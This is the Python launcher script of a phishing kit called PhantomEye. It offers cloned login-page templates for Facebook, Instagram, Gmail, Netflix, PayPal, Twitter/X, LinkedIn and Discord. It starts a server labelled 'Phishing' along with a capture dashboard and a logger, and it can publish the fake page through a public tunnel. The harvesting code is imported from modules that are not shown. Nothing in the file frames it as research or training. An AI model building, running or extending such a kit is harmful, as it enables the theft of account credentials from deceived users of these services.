#!/usr/bin/env python3
# PhantomEye v1.1 — argparse version (no typer)

import sys
import signal
import argparse
from pathlib import Path
import yaml
from rich.console import Console
from rich.panel import Panel
from rich.table import Table
from rich.prompt import Prompt
from rich import box

from core.server import create_apps
from core.tunnel import start_tunnel
from core.logger import CaptureLogger
from core.utils import check_deps, clear_screen, banner

console = Console()

TEMPLATES = {
    "1": ("Facebook", "facebook"),
    "2": ("Instagram", "instagram"),
    "3": ("Gmail", "gmail"),
    "4": ("Netflix", "netflix"),
    "5": ("PayPal", "paypal"),
    "6": ("Twitter / X", "twitter"),
    "7": ("LinkedIn", "linkedin"),
    "8": ("Discord", "discord"),
}

def load_config():
    cfg = Path("config.yaml")
    if cfg.exists():
        with open(cfg) as f:
            return yaml.safe_load(f) or {}
    return {}

def main():
    parser = argparse.ArgumentParser(description="PhantomEye")
    parser.add_argument("--port", "-p", type=int, default=8080)
    parser.add_argument("--tunnel", "-t", default="none")
    parser.add_argument("--dash-port", type=int, default=9090)
    args = parser.parse_args()

    signal.signal(signal.SIGINT, lambda s, f: sys.exit(0))
    clear_screen()
    banner()

    if not check_deps():
        console.print("[red]Missing deps. pip install -r requirements.txt --break-system-packages[/]")
        sys.exit(1)

    config = load_config()

    table = Table(title="Templates", box=box.ROUNDED, header_style="bold cyan")
    table.add_column("ID", width=4)
    table.add_column("Service")
    for k, v in TEMPLATES.items():
        table.add_row(k, v[0])
    console.print(table)

    choice = Prompt.ask("\n[bold]Select template[/]", choices=list(TEMPLATES.keys()), default="1")
    name, template = TEMPLATES[choice]

    console.print(Panel(
        f"[bold]Template:[/] {name}\n[bold]Phish Port:[/] {args.port}\n[bold]Dashboard:[/] {args.dash_port}\n[bold]Tunnel:[/] {args.tunnel}",
        title="Config", border_style="green"
    ))

    logger = CaptureLogger(template, config)

    console.print("\n[bold cyan]→ Starting servers...[/]")
    create_apps(template, args.port, args.dash_port, logger, config)

    public_url = None
    if args.tunnel.lower() != "none":
        console.print(f"[bold cyan]→ Starting {args.tunnel}...[/]")
        public_url = start_tunnel(args.tunnel, args.port)

    console.print(Panel(
        f"[bold green]Phishing:[/]  http://127.0.0.1:{args.port}\n"
        f"[bold green]Dashboard:[/] http://127.0.0.1:{args.dash_port}\n"
        f"[bold green]Public:[/]    {public_url or 'None'}",
        title="PhantomEye Live", border_style="magenta"
    ))

    console.print("[bold green]Listening... Ctrl+C to stop[/]\n")
    signal.pause()

if __name__ == "__main__":
    main()
